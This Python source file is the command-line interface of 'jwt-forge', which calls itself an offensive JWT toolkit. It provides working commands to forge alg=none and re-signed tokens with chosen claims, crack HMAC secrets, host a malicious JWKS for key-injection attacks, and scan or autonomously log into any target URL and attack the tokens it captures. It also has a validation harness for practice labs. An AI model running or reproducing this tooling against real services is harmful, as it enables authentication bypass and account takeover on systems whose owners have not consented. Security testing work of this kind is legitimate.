"""jwt-forge command-line interface."""
from __future__ import annotations

import argparse
import json
import sys
import time

import yaml
from rich.console import Console
from rich.table import Table

from . import __version__
from .jwt_codec import JWT, json_b64
from . import keys as K
from .runner import Profile, run_profile

console = Console()


def _log(msg: str) -> None:
    console.print(msg, highlight=False)


# --------------------------------------------------------------------------- #
# decode                                                                       #
# --------------------------------------------------------------------------- #
def cmd_decode(args) -> int:
    jwt = JWT.parse(args.token)
    console.print("[bold]Header[/bold]:")
    console.print_json(json.dumps(jwt.header))
    console.print("[bold]Payload[/bold]:")
    console.print_json(json.dumps(jwt.payload))
    console.print(f"[bold]Signature[/bold]: {len(jwt.signature)} bytes")

    warns = []
    alg = jwt.alg
    if alg.lower() == "none":
        warns.append("alg=none — unsigned token accepted?")
    if alg.upper().startswith("HS"):
        warns.append("HMAC alg — try weak-secret cracking + empty-secret.")
    if alg.upper().startswith(("RS", "PS", "ES")):
        warns.append("Asymmetric alg — try jwk/jku/kid injection + algorithm confusion.")
    for h in ("jwk", "jku", "kid", "x5c", "x5u"):
        if h in jwt.header:
            warns.append(f"header '{h}' present — attacker-controllable key pointer.")
    for w in warns:
        console.print(f"  [yellow]![/yellow] {w}")
    return 0


# --------------------------------------------------------------------------- #
# forge (single attack, manual)                                                #
# --------------------------------------------------------------------------- #
def cmd_forge(args) -> int:
    jwt = JWT.parse(args.token)
    claims = {}
    for kv in args.claim or []:
        k, _, v = kv.partition("=")
        claims[k] = v
    payload = dict(jwt.payload)
    payload.update(claims)

    if args.attack == "alg-none":
        header = dict(jwt.header)
        header["alg"] = "none"
        print(f"{json_b64(header)}.{json_b64(payload)}.")
    elif args.attack == "hs-sign":
        if not args.key:
            console.print("[red]--key required for hs-sign[/red]")
            return 2
        forged = JWT(header=dict(jwt.header), payload=payload)
        print(forged.resign(alg=args.alg or "HS256", key=args.key.encode()))
    else:
        console.print(f"[red]unknown --attack {args.attack}[/red]")
        return 2
    return 0


# --------------------------------------------------------------------------- #
# crack                                                                        #
# --------------------------------------------------------------------------- #
def cmd_crack(args) -> int:
    from .attacks.c_weak_secret import _crack_python, _crack_hashcat, _find_wordlist
    from .attacks.base import Context

    jwt = JWT.parse(args.token)
    if not jwt.alg.upper().startswith("HS"):
        console.print("[red]not an HMAC token[/red]")
        return 2
    ctx = Context(base_url="", client=None, wordlist=args.wordlist, log=_log)  # type: ignore
    wl = args.wordlist or _find_wordlist(ctx)
    if not wl:
        console.print("[red]no wordlist (pass --wordlist or add wordlists/jwt.secrets.list)[/red]")
        return 2
    secret = _crack_hashcat(jwt.raw or jwt.serialize(), wl, ctx) or _crack_python(jwt, wl, ctx)
    if secret:
        console.print(f"[green]secret found:[/green] {secret!r}")
        return 0
    console.print("[red]secret not found in wordlist[/red]")
    return 1


# --------------------------------------------------------------------------- #
# serve-jwks                                                                   #
# --------------------------------------------------------------------------- #
def cmd_serve_jwks(args) -> int:
    from .exploit_server import JWKSServer

    if args.key:
        priv = K.load_private_pem(open(args.key, "rb").read())
    else:
        priv = K.gen_rsa()
        open("jwtforge_priv.pem", "wb").write(K.private_pem(priv))
        console.print("[green]generated jwtforge_priv.pem[/green]")
    jwk = K.rsa_public_jwk(priv.public_key())
    srv = JWKSServer(K.jwks_document(jwk), host=args.host, port=args.port).start()
    console.print(f"[bold]JWKS URL:[/bold] {srv.url}")
    console.print(f"[bold]kid:[/bold] {jwk['kid']}  (use this in your token header)")
    console.print("Ctrl-C to stop.")
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        srv.stop()
    return 0


# --------------------------------------------------------------------------- #
# scan (real-world target — sqlmap/dalfox style)                               #
# --------------------------------------------------------------------------- #
def cmd_scan(args) -> int:
    from .http_target import from_raw_request, from_url
    from .scanner import ScanOptions, scan

    if args.request:
        raw = open(args.request).read()
        target = from_raw_request(raw, scheme=args.scheme, host_override=args.host)
    elif args.url:
        target = from_url(args.url, headers=args.header, cookie=args.cookie,
                          data=args.data, method=args.method)
    else:
        console.print("[red]provide -r/--request FILE or -u/--url URL[/red]")
        return 2

    opts = ScanOptions(
        proxy=args.proxy, verify_tls=not args.insecure, wordlist=args.wordlist,
        token_override=args.token, second_token=args.token2,
        exploit_server_url=args.exploit_server, verbose=args.verbose,
    )
    report = scan(target, opts, log=_log if args.verbose else (lambda *_: None))

    table = Table(title=f"jwt-forge scan — {report.target}")
    table.add_column("Severity"); table.add_column("Finding")
    table.add_column("Confidence"); table.add_column("Attack")
    sev_color = {"critical": "red", "high": "red", "medium": "yellow", "low": "cyan", "info": "white"}
    for f in report.sorted_findings():
        c = sev_color.get(f.severity, "white")
        table.add_row(f"[{c}]{f.severity.upper()}[/{c}]", f.title, f.confidence, f.attack)
    console.print(table)
    for n in report.notes:
        console.print(f"[yellow]note:[/yellow] {n}")
    if not report.findings:
        console.print("[green]no JWT vulnerabilities detected[/green]")

    if args.out:
        open(args.out + ".md", "w").write(report.to_markdown())
        open(args.out + ".json", "w").write(report.to_json())
        console.print(f"reports written: {args.out}.md / {args.out}.json")
    return 0 if report.findings else 1


# --------------------------------------------------------------------------- #
# auto (autonomous: URL in -> recon -> acquire token -> scan)                   #
# --------------------------------------------------------------------------- #
def cmd_auto(args) -> int:
    import httpx
    from .recon import acquire
    from .scanner import ScanOptions, scan

    log = _log if args.verbose else (lambda *_: None)
    kw = {"timeout": 20, "verify": not args.insecure, "follow_redirects": False}
    if args.proxy:
        kw["proxy"] = args.proxy
    client = httpx.Client(**kw)
    console.print(f"[bold]auto[/bold]: acquiring a JWT from {args.url} ...")

    # Stage 1 — fast HTTP recon (cookie-JWT / anonymous token / form login)
    acq = acquire(args.url, client, log=log, username=args.username,
                  password=args.password, login_url=args.login_url,
                  user_field=args.user_field, pass_field=args.pass_field)
    for n in acq.notes:
        console.print(f"[yellow]recon:[/yellow] {n}")
    target = acq.target
    how = acq.how

    # Stage 2 — headless browser (localStorage/SPA tokens + real auth requests)
    if not target and args.browser:
        from .browser_capture import capture, HAVE_SELENIUM
        if not HAVE_SELENIUM:
            console.print("[yellow]--browser requested but selenium is not installed.[/yellow]")
        else:
            console.print("[bold]auto[/bold]: no HTTP token; launching headless browser ...")
            cap = capture(args.url, log=log, username=args.username, password=args.password,
                          login_url=args.login_url, headless=not args.headful,
                          wait=args.wait)
            for n in cap.notes:
                console.print(f"[yellow]browser:[/yellow] {n}")
            if cap.target:
                target = cap.target
                how = f"browser capture ({cap.where})"

    if not target:
        console.print("[red]could not acquire a token automatically.[/red] "
                      "Try --browser (headless), add --username/--password, or capture a "
                      "logged-in request and use `scan -r`.")
        client.close()
        return 2
    console.print(f"[green]acquired[/green] token via {how}; attacking {target.url}")
    client.close()
    acq.target = target

    opts = ScanOptions(proxy=args.proxy, verify_tls=not args.insecure,
                       wordlist=args.wordlist, verbose=args.verbose)
    report = scan(acq.target, opts, log=log)

    table = Table(title=f"jwt-forge auto — {report.target}")
    table.add_column("Severity"); table.add_column("Finding")
    table.add_column("Confidence"); table.add_column("Attack")
    colr = {"critical": "red", "high": "red", "medium": "yellow", "low": "cyan"}
    for f in report.sorted_findings():
        c = colr.get(f.severity, "white")
        table.add_row(f"[{c}]{f.severity.upper()}[/{c}]", f.title, f.confidence, f.attack)
    console.print(table)
    for n in report.notes:
        console.print(f"[yellow]note:[/yellow] {n}")
    if not report.findings:
        console.print("[green]no JWT vulnerabilities detected[/green]")
    if args.out:
        open(args.out + ".md", "w").write(report.to_markdown())
        open(args.out + ".json", "w").write(report.to_json())
        console.print(f"reports written: {args.out}.md / {args.out}.json")
    return 0 if report.findings else 1


# --------------------------------------------------------------------------- #
# scan-profile (validation harness for labs / DVWA with known markers)         #
# --------------------------------------------------------------------------- #
def cmd_scan_profile(args) -> int:
    with open(args.profile) as f:
        prof = Profile.from_dict(yaml.safe_load(f))
    if args.base_url:
        prof.base_url = args.base_url
    if args.exploit_server:
        prof.exploit_server_url = args.exploit_server

    report = run_profile(
        prof, token=args.token, proxy=args.proxy, verify=not args.insecure,
        log=_log if args.verbose else (lambda *_: None), wordlist=args.wordlist,
    )

    table = Table(title=f"jwt-forge profile — {prof.name}")
    table.add_column("Attack"); table.add_column("Note"); table.add_column("HTTP")
    table.add_column("Success")
    for a in report.attempts:
        table.add_row(a.attack, a.note, str(a.status),
                      "[green]yes[/green]" if a.success else "no")
    console.print(table)

    if report.winning_attack:
        console.print(f"[bold green]EXPLOITED[/bold green] via {report.winning_attack}")
        console.print(f"solved banner: {report.solved}")
    else:
        console.print("[bold red]not exploited[/bold red]")

    if args.out:
        open(args.out + ".md", "w").write(report.to_markdown())
        open(args.out + ".json", "w").write(report.to_json())
        console.print(f"reports written: {args.out}.md / {args.out}.json")
    return 0 if report.winning_attack else 1


# --------------------------------------------------------------------------- #
# arg parsing                                                                  #
# --------------------------------------------------------------------------- #
def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="jwt-forge", description="Offensive JWT toolkit")
    p.add_argument("--version", action="version", version=f"jwt-forge {__version__}")
    sub = p.add_subparsers(dest="cmd", required=True)

    d = sub.add_parser("decode", help="decode + flag weaknesses")
    d.add_argument("token")
    d.set_defaults(func=cmd_decode)

    # real-world scan (primary)
    s = sub.add_parser("scan", help="detect JWT vulns on a real target (like sqlmap/dalfox)")
    src = s.add_mutually_exclusive_group(required=True)
    src.add_argument("-r", "--request", help="raw HTTP request file (Burp 'Copy to file')")
    src.add_argument("-u", "--url", help="target URL")
    s.add_argument("--scheme", default="https", help="scheme for -r requests (default https)")
    s.add_argument("--host", help="override Host for -r requests")
    s.add_argument("-H", "--header", action="append", help="extra header (repeatable), for -u")
    s.add_argument("-b", "--cookie", help="Cookie header value, for -u")
    s.add_argument("-d", "--data", help="request body, for -u")
    s.add_argument("--method", help="HTTP method override, for -u")
    s.add_argument("--token", help="explicitly specify the JWT to attack")
    s.add_argument("--token2", help="a 2nd JWT from the same key (algorithm-confusion-no-key)")
    s.add_argument("--exploit-server", help="target-reachable base URL to host jku JWKS")
    s.add_argument("--wordlist", help="HMAC crack wordlist (jwt.secrets.list)")
    s.add_argument("--proxy", help="e.g. http://127.0.0.1:8080")
    s.add_argument("--insecure", action="store_true", help="disable TLS verify")
    s.add_argument("--verbose", action="store_true")
    s.add_argument("--out", help="write <out>.md / <out>.json")
    s.set_defaults(func=cmd_scan)

    # autonomous: URL in -> recon -> acquire -> scan
    a = sub.add_parser("auto", help="autonomous: give a URL, it finds the JWT and attacks")
    a.add_argument("-u", "--url", required=True, help="target base URL (or app URL)")
    a.add_argument("--username", help="credentials for auto-login")
    a.add_argument("--password", help="credentials for auto-login")
    a.add_argument("--login-url", help="explicit login endpoint (else auto-discovered)")
    a.add_argument("--user-field", default="username", help="login form username field")
    a.add_argument("--pass-field", default="password", help="login form password field")
    a.add_argument("--browser", action="store_true",
                   help="use a headless browser to capture localStorage/SPA tokens")
    a.add_argument("--headful", action="store_true", help="show the browser (debug)")
    a.add_argument("--wait", type=float, default=4.0, help="browser settle time (s)")
    a.add_argument("--wordlist", help="HMAC crack wordlist")
    a.add_argument("--proxy")
    a.add_argument("--insecure", action="store_true")
    a.add_argument("--verbose", action="store_true")
    a.add_argument("--out", help="write <out>.md / <out>.json")
    a.set_defaults(func=cmd_auto)

    # profile-based validation harness (labs / DVWA)
    sp = sub.add_parser("scan-profile", help="validation harness with known success markers")
    sp.add_argument("--profile", required=True)
    sp.add_argument("--token", help="skip login; use this token")
    sp.add_argument("--base-url", help="override profile base_url")
    sp.add_argument("--exploit-server", help="exploit-server base URL (for jku)")
    sp.add_argument("--wordlist")
    sp.add_argument("--proxy", help="e.g. http://127.0.0.1:8080")
    sp.add_argument("--insecure", action="store_true", help="disable TLS verify")
    sp.add_argument("--verbose", action="store_true")
    sp.add_argument("--out", help="write <out>.md / <out>.json")
    sp.set_defaults(func=cmd_scan_profile)

    f = sub.add_parser("forge", help="manually forge a single token")
    f.add_argument("--attack", required=True, choices=["alg-none", "hs-sign"])
    f.add_argument("--token", required=True)
    f.add_argument("--claim", action="append", help="claim=value (repeatable)")
    f.add_argument("--key", help="secret for hs-sign")
    f.add_argument("--alg", help="alg for hs-sign (default HS256)")
    f.set_defaults(func=cmd_forge)

    c = sub.add_parser("crack", help="crack a weak HMAC secret")
    c.add_argument("--token", required=True)
    c.add_argument("--wordlist")
    c.set_defaults(func=cmd_crack)

    j = sub.add_parser("serve-jwks", help="host a malicious JWKS")
    j.add_argument("--key", help="private key PEM (generated if omitted)")
    j.add_argument("--host", default="0.0.0.0")
    j.add_argument("--port", type=int, default=8000)
    j.set_defaults(func=cmd_serve_jwks)

    return p


def main(argv=None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
